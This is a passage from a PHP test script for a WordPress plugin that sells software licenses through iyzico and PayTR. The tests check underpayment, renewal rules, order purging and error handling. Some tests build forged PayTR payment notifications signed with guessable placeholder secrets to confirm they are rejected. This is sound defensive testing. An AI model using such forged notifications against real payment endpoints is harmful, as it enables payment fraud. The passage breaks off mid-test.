check($stokPlan->summary() === "1 bilgisayar, 1\u{00A0}yıl" && Plan::duration(180) === "6\u{00A0}ay" && Plan::duration(45) === "45\u{00A0}gün", 'süre metni');
$so = $orders->create($stokPlan, 'paytr', $form, null, '81.2.3.4');
$sp = $orders->paid($so['id'], 'paytr', 'paytr:' . $so['id'], 299000, 'TRY', Orders::planFor($so, []));
check($sp['licenses'][0]['product'] === Products::STOK, 'Stok paketi Stok lisansı üretir (sipariş anındaki paketten)');
$stokKey = $issuer->keyFor($sp['licenses'][0]['id']);
try {
    $orders->create($renewal, 'paytr', $form, $stokKey, '81.2.3.4');
    check(false, 'Randevu yenilemesi Stok anahtarıyla alınamamalı');
} catch (Error $e) {
    check(str_contains($e->getMessage(), 'Vernuko Stok içindir'), 'yanlış programın yenilemesi: açık mesaj');
}
$stokRenewal = new Plan('stok-yenileme', 'Stok yenileme', 199000, 'renewal', 'Standart', 1, 365, Products::STOK);
$sr = $orders->create($stokRenewal, 'paytr', $form, $stokKey, '81.2.3.4');
check($sr['renew_license_id'] === $sp['licenses'][0]['id'], 'Stok yenilemesi Stok anahtarıyla alınır');
$extBody = json_encode(['saleId' => 'shop-2001', 'customerName' => 'Servis', 'product' => Products::SERVIS]);
[$st, $x] = $ext->handle('v1/sales', ExternalSales::sign($secret, $extBody, $now), $extBody);
check($st === 200 && $x['product'] === Products::SERVIS && $issuer->license($x['licenseId'])['product'] === Products::SERVIS, 'dış satış programı seçer');
$extBad = json_encode(['saleId' => 'shop-2002', 'customerName' => 'X', 'product' => 'vernuko-yok']);
[$st, $x] = $ext->handle('v1/sales', ExternalSales::sign($secret, $extBad, $now), $extBad);
check($st === 400 && $x['code'] === 'license.product', 'dış satış: bilinmeyen program 400');
$extDefault = json_encode(['saleId' => 'shop-2003', 'customerName' => 'Y']);
[, $x] = $ext->handle('v1/sales', ExternalSales::sign($secret, $extDefault, $now), $extDefault);
check($x['product'] === Products::RANDEVU, 'dış satış: program yazılmazsa Randevu (eski entegrasyonlar)');

// ---------------- Lisanslarım bağlantısı
$secretKey = 'gizli-anahtar-xxxxxxxxxxxxxxxxxxxxxxxx';
$link = MagicLink::create($secretKey, 'Isil@Example.com', $now);
check(MagicLink::verify($secretKey, $link, $now + 60) === 'isil@example.com', 'giriş bağlantısı geçerli');
check(MagicLink::verify($secretKey, $link, $now + 3600) === null, 'süresi geçmiş bağlantı');
check(MagicLink::verify($secretKey, str_replace('.', '.1', $link), $now) === null && MagicLink::verify('baska', $link, $now) === null, 'değiştirilmiş bağlantı');

// ---------------- 1.5.1: denetim bulguları
// iyzico: what was actually paid (paidPrice) is compared with the order, not the basket price it echoes back (price)
$signed = static function (array $over, string $secretKey = 'SECRET') {
    $r = $over + ['status' => 'success', 'paymentStatus' => 'SUCCESS', 'paymentId' => '555', 'currency' => 'TRY', 'conversationId' => $over['basketId'], 'token' => 'tok', 'fraudStatus' => 1];
    $r['signature'] = hash_hmac('sha256', implode(':', [$r['paymentStatus'], $r['paymentId'], $r['currency'], $r['basketId'], $r['conversationId'], Iyzico::price($r['paidPrice']), Iyzico::price($r['price']), $r['token']]), $secretKey);
    return [200, json_encode($r)];
};
$http = new FakeHttp();
$iyz = new Iyzico($http, 'APIKEY', 'SECRET', Iyzico::SANDBOX);
$under = $orders->create($plan, 'iyzico', $form, null, '81.2.3.4');
$http->respond = fn () => $signed(['basketId' => $under['id'], 'price' => 4990.0, 'paidPrice' => 1.0]);
$res = $iyz->retrieve('tok');
check(($res['paidKurus'] ?? null) === 100, 'iyzico: ödenen tutar paidPrice alanından okunur (price değil)');
try {
    $orders->paid($under['id'], 'iyzico', $res['paymentId'], $res['paidKurus'] ?? $res['priceKurus'], $res['currency'], $plan);
    check(false, 'iyzico: 1 TL ödenmiş 4.990 TL\'lik sipariş lisans almamalı');
} catch (Error $e) {
    check($e->errorCode === 'order.amount' && $issuer->orderLicenses('own:' . $under['id']) === [], 'iyzico: eksik ödenen sipariş lisans almaz');
}
$http->respond = fn () => $signed(['basketId' => $under['id'], 'price' => 4990.0, 'paidPrice' => 5239.5]);
check(($iyz->retrieve('tok')['paidKurus'] ?? null) === 523950, 'iyzico: taksit farkıyla ödenen tutar');

// Placeholder or empty provider settings are "not set up" (a sample wp-config line must not open the notification endpoint)
$real = ['123456', 'Tk9aQ2xLm4Rs8YbN', 'Hq3ZpW7uJd5GcV2e'];
check(Paytr::fromSettings($http, ...$real) instanceof Paytr && Paytr::fromSettings($http, 123456, $real[1], $real[2]) instanceof Paytr, 'PayTR: gerçek değerlerle kurulu');
$placeholders = ['...', '', '   ', 'xxxxxxxxxxxxxxxx', '****************', 'your-merchant-key', 'CHANGE_ME', '<merchant key>', 'BURAYA-YAZIN', 'placeholder', '0000000000000000', 'kisa', null, false, true, []];
$accepted = [];
foreach ($placeholders as $bad) {
    foreach ([[$real[0], $bad, $real[2]], [$real[0], $real[1], $bad]] as $args) {
        if (Paytr::fromSettings($http, ...$args) !== null) {
            $accepted[] = var_export($bad, true);
        }
    }
}
check($accepted === [], 'PayTR: boş ya da örnek anahtar/salt kurulu sayılmaz' . ($accepted ? ' (kabul edilen: ' . implode(', ', array_unique($accepted)) . ')' : ''));
check(Paytr::fromSettings($http, '', $real[1], $real[2]) === null && Paytr::fromSettings($http, '...', $real[1], $real[2]) === null && Paytr::fromSettings($http, 'your-merchant-id', $real[1], $real[2]) === null, 'PayTR: boş ya da örnek mağaza numarası kurulu sayılmaz');
check(Iyzico::fromSettings($http, 'sandbox-Qm4Rs8YbNTk9aQ2xL', 'sandbox-Jd5GcV2eHq3ZpW7u') instanceof Iyzico && Iyzico::fromSettings($http, '...', 'sandbox-Jd5GcV2eHq3ZpW7u') === null
    && Iyzico::fromSettings($http, 'sandbox-Qm4Rs8YbNTk9aQ2xL', '...') === null && Iyzico::fromSettings($http, 'your-api-key', 'your-secret-key') === null, 'iyzico: boş ya da örnek anahtar kurulu sayılmaz');
$forged = ['merchant_oid' => 'VK00000000000000000000', 'status' => 'success', 'total_amount' => '499000', 'hash' => base64_encode(hash_hmac('sha256', 'VK00000000000000000000' . '...' . 'success' . '499000', '...', true))];
check(Paytr::fromSettings($http, '123456', '...', '...') === null, 'PayTR: "..." ile yazılmış örnek ayar bildirim kabul etmez (uç nokta "kurulu değil" der)');

// A cancelled (refunded) license is not brought back by buying a renewal; nobody pays for a renewal that will be refused
$gone = $issuer->createLicense('İade Edilmiş', 'iade@example.com', null, 'Standart', 2, 365, 'manual');
$issuer->cancel($gone['id'], true, 'test: iade');
try {
    $orders->create($renewal, 'paytr', $form, $gone['key'], '81.2.3.4');
    check(false, 'iptal edilmiş lisansa yenileme siparişi açılmamalı');
} catch (Error $e) {
    check($e->errorCode === 'order.invalid' && str_contains($e->getMessage(), 'yenilenemez'), 'iptal/iade edilmiş lisansa yenileme siparişi açılmaz (ödeme alınmadan)');
}
$goneBody = json_encode(['saleId' => 'shop-3001', 'kind' => 'renewal', 'licenseKey' => $gone['key'], 'days' => 365]);
[$st, $x] = $ext->handle('v1/sales', ExternalSales::sign($secret, $goneBody, $now), $goneBody);
check($st === 409 && ($x['code'] ?? '') === 'grant.cancelled' && array_keys($x) === ['code', 'message'] && $issuer->license($gone['id'])['status'] === 'cancelled', 'dış yenileme iptal edilmiş lisansı diriltmez (409 grant.cancelled)');

// A failing database on the sales endpoint: the usual error reply, no PHP fatal, nothing internal in it
$brokenDb = new class implements Db {
    public function rows(string $sql, array $params = []): array
    {
        throw new RuntimeException('Veritabanı hatası: Table wp_vernuko_grants is marked as crashed');
    }

    public function execute(string $sql, array $params = []): int
    {
        throw new RuntimeException('Veritabanı hatası: Table wp_vernuko_grants is marked as crashed');
    }

    public function transaction(callable $work): mixed
    {
        return $work();
    }
};
$log = tempnam(sys_get_temp_dir(), 'vk-log');
ini_set('error_log', $log);
$brokenBody = json_encode(['saleId' => 'shop-3002', 'customerName' => 'X']);
try {
    [$st, $x] = (new ExternalSales(new Issuer($brokenDb, Signer::fromPem($pem, 'k1'), random_bytes(32), clock: $clock), $secret))->handle('v1/sales', ExternalSales::sign($secret, $brokenBody, $now), $brokenBody);
    check($st === 500 && $x['code'] === 'server.error' && array_keys($x) === ['code', 'message'] && !str_contains($x['message'], 'crashed'), 'dış satış: veritabanı hatası 500 server.error, iç ayrıntı sızmaz');
} catch (Throwable $t) {
    check(false, 'dış satış: veritabanı hatası uç noktadan dışarı taştı: ' . get_class($t));
}
ini_restore('error_log');
unlink($log);

// ---------------- 1.5.1: bekleyen siparişler — ödeme başlatıldıysa 3 günde silinmez
$purgeDb = new PdoDb(new PDO('sqlite::memory:'));
$purgeDb->createSchema();
$pIssuer = new Issuer($purgeDb, Signer::fromPem($pem, 'k1'), random_bytes(32), clock: $clock);
$pOrders = new Orders($purgeDb, $pIssuer);
$status = static fn (string $id): ?string => $purgeDb->rows('SELECT status FROM {orders} WHERE id = ?', [$id])[0]['status'] ?? null;
$planOf = static fn (array $o): Plan => Orders::planFor($o, []);
$start = $now;
$neverStarted = $pOrders->create($plan, 'iyzico', $form, null, '81.2.3.4');
$failedOrder = $pOrders->create($plan, 'paytr', $form, null, '81.2.3.4');
$pOrders->failed($failedOrder['id'], 'kart reddedildi');
$paidIyz = $pOrders->create($plan, 'iyzico', $form, null, '81.2.3.4');   // paid at iyzico; the customer closed the tab
$pOrders->setProviderToken($paidIyz['id'], 'tok-paid');
$openIyz = $pOrders->create($plan, 'iyzico', $form, null, '81.2.3.4');   // iyzico never gives a result
$pOrders->setProviderToken($openIyz['id'], 'tok-open');
$paytrOrder = $pOrders->create($plan, 'paytr', $form, null, '81.2.3.4'); // PayTR's notification has not arrived (yet)
$pOrders->setProviderToken($paytrOrder['id'], 'tok-paytr');
$done = $pOrders->create($plan, 'paytr', $form, null, '81.2.3.4');
$pOrders->paid($done['id'], 'paytr', 'paytr:' . $done['id'], 499000, 'TRY', $plan);

$now = $start + 4 * 86400;
$pOrders->purgeStale();
check($status($neverStarted['id']) === null && $status($failedOrder['id']) === null, 'ödemesi hiç başlamamış ve başarısız siparişler 3 günde silinir (eskisi gibi)');
check($status($paidIyz['id']) === 'pending' && $status($openIyz['id']) === 'pending' && $status($paytrOrder['id']) === 'pending' && $status($done['id']) === 'paid', 'ödemesi başlatılmış bekleyen sipariş 3 günde silinmez');

// The daily run asks iyzico about its pending orders (PayTR cannot be asked: it reports by itself)
$iyzHttp = new FakeHttp();
$pIyz = new Iyzico($iyzHttp, 'APIKEY', 'SECRET', Iyzico::SANDBOX);
$iyzHttp->respond = function (string $url, array $h, $body) use ($signed, $paidIyz) {
    $token = json_decode($body, true)['token'];
    return $token === 'tok-paid' ? $signed(['basketId' => $paidIyz['id'], 'price' => 4990.0, 'paidPrice' => 4990.0, 'token' => 'tok-paid']) : [200, '{"status":"failure","errorCode":"5000","errorMessage":"tamamlanmamış"}'];
};
$mailed = [];
$asked = [];
$ask = function (array $o) use ($pOrders, $pIyz, $planOf, &$mailed, &$asked): void {
    $asked[] = $o['id'];
    $pOrders->settleIyzico($pIyz, $o['id'], (string) $o['provider_token'], $planOf, function (array $r) use (&$mailed): void {
        $mailed[] = $r['order']['id'];
    }, true);
};
$pOrders->purgeStale($ask);
sort($asked);
$expectAsked = [$paidIyz['id'], $openIyz['id']];
sort($expectAsked);
check($asked === $expectAsked, 'günlük denetim yalnızca ödemesi başlatılmış bekleyen iyzico siparişlerini sorar');
check($status($paidIyz['id']) === 'paid' && count($pIssuer->orderLicenses('own:' . $paidIyz['id'])) === 1 && $mailed === [$paidIyz['id']], 'iyzico\'da ödenmiş ama müşterisi dönmemiş sipariş: lisans verilir, e-posta gönderilir');
check($status($openIyz['id']) === 'pending' && (int) $pOrders->find($openIyz['id'])['checked_at'] === $now, 'iyzico sonuç vermediyse sipariş bekler; ne zaman sorulduğu yazılır');
$asked = [];
$now += 3600;
$pOrders->purgeStale($ask);
check($asked === [], 'aynı sipariş bir saat sonra yeniden sorulmaz');
$now += 2 * 86400; // day 6: older than 3 days → once a week
$pOrders->purgeStale($ask);
check($asked === [], 'üç günden eski sipariş haftada bir sorulur (iki gün sonra sorulmaz)');
$now += 6 * 86400; // day 12
$pOrders->purgeStale($ask);
check($asked === [$openIyz['id']], 'üç günden eski sipariş bir hafta sonra yeniden sorulur');
// Day 31: given up — asked one last time, then deleted with a line for the admin (order number only)
$now = $start + 31 * 86400;
$asked = [];
$pOrders->purgeStale($ask);
$purged = array_column($pIssuer->auditLines([Orders::PURGED], $start), 'detail');
check($asked === [$openIyz['id']] && $status($openIyz['id']) === null && $status($paytrOrder['id']) === null && $status($paidIyz['id']) === 'paid' && $status($done['id']) === 'paid', '30 günde sonuçlanmayan başlatılmış sipariş son kez sorulup silinir; ödenmişler hiç silinmez');
check(count($purged) === 2 && str_contains(implode(' ', $purged), $openIyz['id']) && str_contains(implode(' ', $purged), $paytrOrder['id']) && !str_contains(implode(' ', $purged), 'isil@example.com') && !str_contains(implode(' ', $purged), 'Işıl'), 'silinen başlatılmış sipariş yönetici kaydına sipariş numarasıyla yazılır (kişisel veri yok)');

// iyzico answers
$now = $start;
$sOrder = $pOrders->create($plan, 'iyzico', $form, null, '81.2.3.4');
$iyzHttp->respond = fn () => [0, ''];
check($pOrders->settleIyzico($pIyz, $sOrder['id'], 'tok', $planOf) === 'unknown' && $status($sOrder['id']) === 'pending', 'iyzico\'ya ulaşılamadı: sipariş olduğu gibi kalır');
$iyzHttp->respond = fn () => $signed(['basketId' => $sOrder['id'], 'price' => 4990.0, 'paidPrice' => 4990.0, 'fraudStatus' => 0]);
check($pOrders->settleIyzico($pIyz, $sOrder['id'], 'tok', $planOf) === 'review' && $status($sOrder['id']) === 'pending', 'iyzico incelemesi sürüyor: sipariş bekler');
$iyzHttp->respond = fn () => $signed(['basketId' => 'VKBASKASIPARIS0000000', 'price' => 4990.0, 'paidPrice' => 4990.0]);
check($pOrders->settleIyzico($pIyz, $sOrder['id'], 'tok', $planOf) === 'unknown' && $status($sOrder['id']) === 'pending', 'başka siparişin ödemesi bu siparişi ödenmiş yapmaz');
$iyzHttp->respond = fn () => $signed(['basketId' => $sOrder['id'], 'price' => 4990.0, 'paidPrice' => 4990.0, 'paymentStatus' => 'FAILURE']);
check($pOrders->settleIyzico($pIyz, $sOrder['id'], 'tok', $planOf) === 'failed' && $status($sOrder['id']) === 'failed', 'iyzico başarısız dedi: sipariş başarısız');

// PayTR says "paid" for an order this site cannot find (deleted, never existed): not "handled" — the admin is told
$pPaytr = new Paytr(new FakeHttp(), '123456', 'KEY123', 'SALT456');
$known = $pOrders->create($plan, 'paytr', $form, null, '81.2.3.4');
check($pOrders->settlePaytr($pPaytr->notification($notify($known['id'], 'success', '499000')), $planOf) === 'paid' && $status($known['id']) === 'paid', 'PayTR bildirimi: bilinen sipariş ödenir');
$before = count($pIssuer->auditLines([Orders::UNMATCHED], $start));
$outcome = $pOrders->settlePaytr($pPaytr->notification($notify('VKSILINMISSIPARIS00001', 'success', '499000')), $planOf);
$lines = $pIssuer->auditLines([Orders::UNMATCHED], $start);
check($outcome === 'unmatched' && count($lines) === $before + 1 && str_contains($lines[0]['detail'], 'VKSILINMISSIPARIS00001') && str_contains($lines[0]['detail'], '4.990,00'), 'PayTR bildirimi: sipariş bulunamadıysa "eşleşmedi" — sipariş no ve tutarla yönetici kaydına yazılır');
$low = $pOrders->create($plan, 'paytr', $form, null, '81.2.3.4');
check($pOrders->settlePaytr($pPaytr->notification($notify($low['id'], 'success', '100')), $planOf) === 'unmatched' && $status($low['id']) === 'mismatch', 'PayTR bildirimi: eksik tutar da yöneticiye bildirilir');
check($pOrders->settlePaytr($pPaytr->notification($notify('VKSILINMISSIPARIS00002', 'failed', '499000')), $planOf) === 'failed' && count($pIssuer->auditLines([Orders::UNMATCHED], $start)) === $before + 2, 'PayTR bildirimi: başarısız ödeme "eşleşmedi" sayılmaz');
$now = $start;

// ---------------- 1.5.1: WordPress katmanı (tests/wp-stubs.php; WordPress kurulu değil, saat gerçek saattir)
require __DIR__ . '/wp-stubs.php';
const WP_IYZICO_SECRET = 'test-iyzico-secret-key';
const WP_PAYTR = ['test-paytr-key', 'test-paytr-salt'];
$wpPdo = WpStubs::boot([
    'VERNUKO_IYZICO_API_KEY' => 'test-iyzico-api-key', 'VERNUKO_IYZICO_SECRET_KEY' => WP_IYZICO_SECRET, 'VERNUKO_IYZICO_SANDBOX' => true,
    'VERNUKO_PAYTR_MERCHANT_ID' => '123456', 'VERNUKO_PAYTR_MERCHANT_KEY' => WP_PAYTR[0], 'VERNUKO_PAYTR_MERCHANT_SALT' => WP_PAYTR[1],
    'VERNUKO_LICENSE_SALES_SECRET' => $secret,
]);
WpStubs::$options['vernuko_plans'] = ['yillik' => $plan->toArray(), 'yenileme' => $renewal->toArray()];
WpStubs::$options['vernuko_sales_settings'] = ['buy_url' => 'https://site.test/satin-al/', 'licenses_url' => 'https://site.test/lisanslarim/'];
$wpIssuer = Plugin::issuer();
$wpOrders = new Orders(new WpDb($GLOBALS['wpdb']), $wpIssuer);
$wpOrder = static fn (string $id): array => $wpPdo->query('SELECT * FROM wp_vernuko_orders WHERE id = ' . $wpPdo->quote($id))->fetch(PDO::FETCH_ASSOC) ?: [];
$toAdmin = static fn (): array => array_values(array_filter(WpStubs::$mails, static fn (array $m) => $m['to'] === 'yonetici@site.test'));
$toCustomer = static fn (): array => array_values(array_filter(WpStubs::$mails, static fn (array $m) => $m['to'] === 'isil@example.com'));
check(array_keys(Checkout::providers()) === ['iyzico', 'paytr'], 'WordPress: anahtarları yazılmış iki sağlayıcı da açık');

// POST v1/pay/iyzico is open to anyone: iyzico is asked only for an order of this site that waits for its payment,
// and not without limit from one address
$waiting = $wpOrders->create($plan, 'iyzico', $form, null, '81.2.3.4');
$wpOrders->setProviderToken($waiting['id'], 'tok');
WpStubs::$http = static fn () => [200, '{"status":"failure","errorCode":"5001","errorMessage":"sonuç yok"}'];
$url = Checkout::iyzicoReturnUrl('VKYOKBOYLEBIRSIPARIS01', 'tok');
check(WpStubs::$requests === [] && str_contains($url, 'vernuko_order=VKYOKBOYLEBIRSIPARIS01'), 'iyzico dönüşü: bilinmeyen sipariş için iyzico\'ya sorulmaz');
Checkout::iyzicoReturnUrl("VK\nX", 'tok');
check(WpStubs::$requests === [], 'iyzico dönüşü: sipariş numarası biçiminde olmayan değerle hiçbir şey yapılmaz');
for ($i = 0; $i < 70; $i++) {
    $url = Checkout::iyzicoReturnUrl($waiting['id'], 'tok');
}
// 70 calls: 30 a minute (60 if the minute changed while the loop ran)
check(count(WpStubs::$requests) >= 29 && count(WpStubs::$requests) <= 60, 'iyzico dönüşü: bir adresten dakikada en çok 30 kez iyzico\'ya sorulur (70 istekte ' . count(WpStubs::$requests) . ')');
check(str_contains($url, 'vernuko_order=' . $waiting['id']), 'iyzico dönüşü: sınırı aşan istek de sipariş sayfasına yönlendirilir');
$_SERVER['REMOTE_ADDR'] = '203.0.113.8';
WpStubs::$requests = [];
WpStubs::$mails = [];
WpStubs::$http = static fn () => $signed(['basketId' => $waiting['id'], 'price' => 4990.0, 'paidPrice' => 4990.0], WP_IYZICO_SECRET);
Checkout::iyzicoReturnUrl($waiting['id'], 'tok');
check($wpOrder($waiting['id'])['status'] === 'paid' && count($toCustomer()) === 1 && str_contains($toCustomer()[0]['body'], 'VRNK-'), 'iyzico dönüşü: başka adresteki müşterinin ödemesi kaydedilir, anahtar e-postayla gider');
Checkout::iyzicoReturnUrl($waiting['id'], 'tok');
check(count(WpStubs::$requests) === 1, 'iyzico dönüşü: ödenmiş sipariş için iyzico\'ya yeniden sorulmaz');

// PayTR: "paid" for an order this site does not have is acknowledged (or PayTR repeats it for ever) but not swallowed
WpStubs::$mails = [];
$ghost = $notify('VKSILINMISSIPARIS00009', 'success', '499000', ...WP_PAYTR);
check(Checkout::paytrReply($ghost) === 'OK', 'PayTR bildirimi: bulunamayan siparişe de "OK" (yoksa PayTR sonsuza dek yineler)');
$lines = $wpIssuer->auditLines([Orders::UNMATCHED], time() - 60);
check(count($lines) === 1 && count($toAdmin()) === 1 && str_contains($toAdmin()[0]['body'], 'VKSILINMISSIPARIS00009') && !str_contains($toAdmin()[0]['body'], 'isil@example.com'),
    'PayTR bildirimi: bulunamayan siparişin ödemesi yöneticiye e-postayla bildirilir ve kayda yazılır');
Checkout::paytrReply($ghost);
check(count($toAdmin()) === 1, 'PayTR bildirimi: aynı bildirim yinelenince yöneticiye ikinci e-posta gitmez');
WpStubs::$admin = true;
ob_start();
Checkout::ordersPage();
$page = (string) ob_get_clean();
check(substr_count($page, 'VKSILINMISSIPARIS00009') === 1 && str_contains($page, '4.990,00') && strpos($page, 'VKSILINMISSIPARIS00009') < strpos($page, '<table'), 'Siparişler sayfası: lisansı verilemeyen ödeme en üstte, sipariş numarası ve tutarıyla, bir kez görünür');
$known = $wpOrders->create($plan, 'paytr', $form, null, '81.2.3.4');
WpStubs::$mails = [];
check(Checkout::paytrReply($notify($known['id'], 'success', '499000', ...WP_PAYTR)) === 'OK' && $wpOrder($known['id'])['status'] === 'paid' && count($toCustomer()) === 1 && $toAdmin() === [],
    'PayTR bildirimi: bilinen sipariş ödenir, anahtar müşteriye gider');
check(Checkout::paytrReply(['hash' => 'x'] + $notify($known['id'], 'success', '499000', ...WP_PAYTR)) !== 'OK', 'PayTR bildirimi: sahte hash "OK" almaz');
// The database fails while the notification is handled: no "OK" (PayTR tries again later), nothing internal in the reply
$retried = $wpOrders->create($plan, 'paytr', $form, null, '81.2.3.4');
$log = tempnam(sys_get_temp_dir(), 'vk-log');
ini_set('error_log', $log);
$GLOBALS['wpdb']->down = true;
try {
    $reply = Checkout::paytrReply($notify($retried['id'], 'success', '499000', ...WP_PAYTR));
} catch (Throwable $t) {
    $reply = 'taştı: ' . get_class($t);
}
$GLOBALS['wpdb']->down = false;
check(!str_starts_with($reply, 'OK') && !str_contains($reply, 'taştı') && !str_contains($reply, 'gone away') && !str_contains($reply, 'vernuko_'), 'PayTR bildirimi: veritabanı hatasında "OK" denmez, hata dışarı taşmaz, iç ayrıntı yazılmaz (' . $reply . ')');
check(Checkout::paytrReply($notify($retried['id'], 'success', '499000', ...WP_PAYTR)) === 'OK' && $wpOrder($retried['id'])['status'] === 'paid', 'PayTR bildirimi: veritabanı dönünce yinelenen bildirim kaydedilir');

// The licensing endpoints: a database failure is the plugin's own 500 reply, not a PHP fatal
Plugin::registerRoutes();
Checkout::routes();
$GLOBALS['wpdb']->down = true;
try {
    $r = WpStubs::rest('vernuko/v1/activate', new WP_REST_Request(json: ['licenseKey' => 'VRNK-AAAAA-AAAAA-AAAAA-AAAAA', 'deviceHash' => str_repeat('a', 32)]));
    check($r->status === 500 && array_keys($r->data) === ['code', 'message'] && $r->data['code'] === 'server.error' && !str_contains($r->data['message'], 'gone away'), 'WordPress: v1/activate veritabanı hatasında 500 server.error, iç ayrıntı sızmaz');
    $body = json_encode(['saleId' => 'shop-4001', 'customerName' => 'X']);
    $r = WpStubs::rest('vernuko/v1/sales', new WP_REST_Request(headers: ['x_vernuko_signature' => ExternalSales::sign($secret, $body, time())], body: $body));
    check($r->status === 500 && $r->data['code'] === 'server.error', 'WordPress: v1/sales veritabanı hatasında 500 server.error');
    $url = Checkout::iyzicoReturnUrl($retried['id'], 'tok');
    check(str_contains($url, 'vernuko_order=' . $retried['id']), 'WordPress: iyzico dönüşü veritabanı hatasında da müşteriyi sipariş sayfasına yollar');
} catch (Throwable $t) {
    check(false, 'WordPress: veritabanı hatası uç noktadan dışarı taştı: ' . get_class($t));
}
$GLOBALS['wpdb']->down = false;
$logged = (string) file_get_contents($log);
check($logged !== '' && !str_contains($logged, 'gone away') && !str_contains($logged, 'isil@example.com') && !str_contains($logged, 'VRNK-'), 'WordPress: sunucu günlüğüne yalnızca nerede olduğu yazılır (SQL, e-posta, anahtar yok)');
ini_restore('error_log');
unlink($log);

// The daily job (WP-Cron): a payment that was started but never reported back is asked from iyzico
Checkout::boot();
do_action('init');
check((WpStubs::$scheduled[Checkout::CRON_HOOK] ?? null) === 'daily' && isset(WpStubs::$actions[Checkout::CRON_HOOK]), 'WordPress: günlük iş zamanlanır');
$lost = $wpOrders->create($plan, 'iyzico', $form, null, '81.2.3.4');
$wpOrders->setProviderToken($lost['id'], 'tok');
$fresh = $wpOrders->create($plan, 'iyzico', $form, null, '81.2.3.4');
$wpOrders->setProviderToken($fresh['id'], 'tok');
$abandoned = $wpOrders->create($plan, 'paytr', $form, null, '81.2.3.4'); // the form was sent, the provider never reached
$wpPdo->exec('UPDATE wp_vernuko_orders SET created_at = ' . (time() - 2 * 3600) . ' WHERE id = ' . $wpPdo->quote($lost['id']));
$wpPdo->exec('UPDATE wp_vernuko_orders SET created_at = ' . (time() - 4 * 86400) . ' WHERE id = ' . $wpPdo->quote($abandoned['id']));
$givenUp = $wpOrders->create($plan, 'paytr', $form, null, '81.2.3.4'); // the card form was shown; PayTR never reported
$wpOrders->setProviderToken($givenUp['id'], 'tok-paytr');
$wpPdo->exec('UPDATE wp_vernuko_orders SET created_at = ' . (time() - 31 * 86400) . ' WHERE id = ' . $wpPdo->quote($givenUp['id']));
WpStubs::$requests = [];
WpStubs::$mails = [];
WpStubs::$http = static fn () => $signed(['basketId' => $lost['id'], 'price' => 4990.0, 'paidPrice' => 4990.0], WP_IYZICO_SECRET);
do_action(Checkout::CRON_HOOK);
check($wpOrder($lost['id'])['status'] === 'paid' && count($toCustomer()) === 1 && count(WpStubs::$requests) === 1, 'günlük iş: müşterinin dönmediği ödenmiş iyzico siparişi bulunur, lisans e-postayla gider (yeni sipariş henüz sorulmaz)');
check($wpOrder($abandoned['id']) === [] && $wpOrder($fresh['id'])['status'] === 'pending', 'günlük iş: ödemesi hiç başlatılmamış eski sipariş silinir, yenisi kalır');
ob_start();
Checkout::ordersPage();
$page = (string) ob_get_clean();
check($wpOrder($givenUp['id']) === [] && str_contains($page, $givenUp['id']) && !str_contains($page, $abandoned['id']), 'günlük iş: 30 günde sonucu gelmeyen başlatılmış sipariş silinir ve Siparişler sayfasında numarasıyla anılır');
Plugin::deactivate();
check(!isset(WpStubs::$scheduled[Checkout::CRON_HOOK]), 'WordPress: eklenti devre dışı kalınca günlük iş kaldırılır');

// A PayTR payment that was started (the card form was shown) is marked as started, so it is kept like iyzico's
$_SERVER['REQUEST_METHOD'] = 'POST';
$_POST = ['vernuko_plan' => 'yillik', '_vknonce' => wp_create_nonce('vernuko_checkout_yillik'), 'vk_terms' => '1', 'vk_privacy' => '1', 'vk_provider' => 'paytr'];
foreach ($form as $k => $value) {
    $_POST['vk_' . $k] = $value;
}
WpStubs::$http = static fn () => [200, '{"status":"success","token":"tok-paytr-iframe"}'];
Checkout::handlePost();
$_POST = [];
$_SERVER['REQUEST_METHOD'] = 'GET';
$shown = $wpPdo->query("SELECT provider_token FROM wp_vernuko_orders WHERE provider = 'paytr' ORDER BY rowid DESC LIMIT 1")->fetchColumn();
check(($GLOBALS['vernuko_checkout_state']['paytr_token'] ?? null) === 'tok-paytr-iframe' && $shown === 'tok-paytr-iframe', 'PayTR: kart formu gösterilen sipariş "ödemesi başlatıldı" diye işaretlenir (3 günde silinmez)');

// "Yenile" on the licenses page: the key is never part of an address
$mine = $wpIssuer->createLicense('Işıl Güzel', 'isil@example.com', null, 'Standart', 1, 365, 'manual', null, [], null, Products::RANDEVU);
$_COOKIE['vk_session'] = MagicLink::create($wpIssuer->keySecret(), 'isil@example.com', time());
$page = Checkout::licensesShortcode();
preg_match_all('/(?:href|action|src)="([^"]*)"/', $page, $addresses);
check(str_contains($page, '<code>' . $mine['key'] . '</code>') && str_contains($page, 'Yenile') && !str_contains(implode(' ', $addresses[1]), 'VRNK-') && !str_contains($page, 'anahtar='),
    'Lisanslarım: "Yenile" anahtarı adrese yazmaz');
check(str_contains($page, 'name="vk_renew_key" value="' . $mine['key'] . '"') && str_contains($page, 'method="post" action="https://site.test/satin-al/?paket=yenileme"'), 'Lisanslarım: "Yenile" anahtarı form alanıyla (POST) yollar');
$_POST = ['vk_renew_key' => $mine['key']];
check(str_contains(Checkout::checkoutShortcode(['plan' => 'yenileme']), 'name="vk_license_key" value="' . $mine['key'] . '"'), 'Satın alma sayfası: "Yenile" ile gelen anahtar yenileme formuna yazılır');
$_POST = [];
unset($_COOKIE['vk_session']);

// A site whose wp-config still has a sample's filler values (constants are per process: a separate one)
$sample = <<<'PHP'
    <?php
    require $argv[1];
    use Vernuko\License\{Checkout, Orders, Plugin, WpDb};
    WpStubs::boot(['VERNUKO_PAYTR_MERCHANT_ID' => '123456', 'VERNUKO_PAYTR_MERCHANT_KEY' => '...', 'VERNUKO_PAYTR_MERCHANT_SALT' => '...',
        'VERNUKO_IYZICO_API_KEY' => 'your-api-key', 'VERNUKO_IYZICO_SECRET_KEY' => 'your-secret-key',
        'VERNUKO_STRIPE_SECRET_KEY' => 'sk_live_...', 'VERNUKO_STRIPE_WEBHOOK_SECRET' => 'whsec_...']);
    update_option('vernuko_plans', ['yillik' => ['name' => 'Yıllık', 'price_kurus' => 499000, 'devices' => 1, 'days' => 365]]);
    $orders = new Orders(new WpDb($GLOBALS['wpdb']), Plugin::issuer());
    $o = $orders->create(Checkout::plans()['yillik'], 'paytr', ['name' => 'Ali Veli', 'email' => 'ali@example.com', 'phone' => '0532 123 45 67', 'address' => 'Cd. 1', 'city' => 'İzmir'], null, '81.2.3.4');
    // Signed with the filler anyone can guess
    $forged = ['merchant_oid' => $o['id'], 'status' => 'success', 'total_amount' => '499000', 'hash' => base64_encode(hash_hmac('sha256', $o['id'] . '...' . 'success' . '499000', '...', true))];
    // A Stripe event signed with the filler anyone can guess
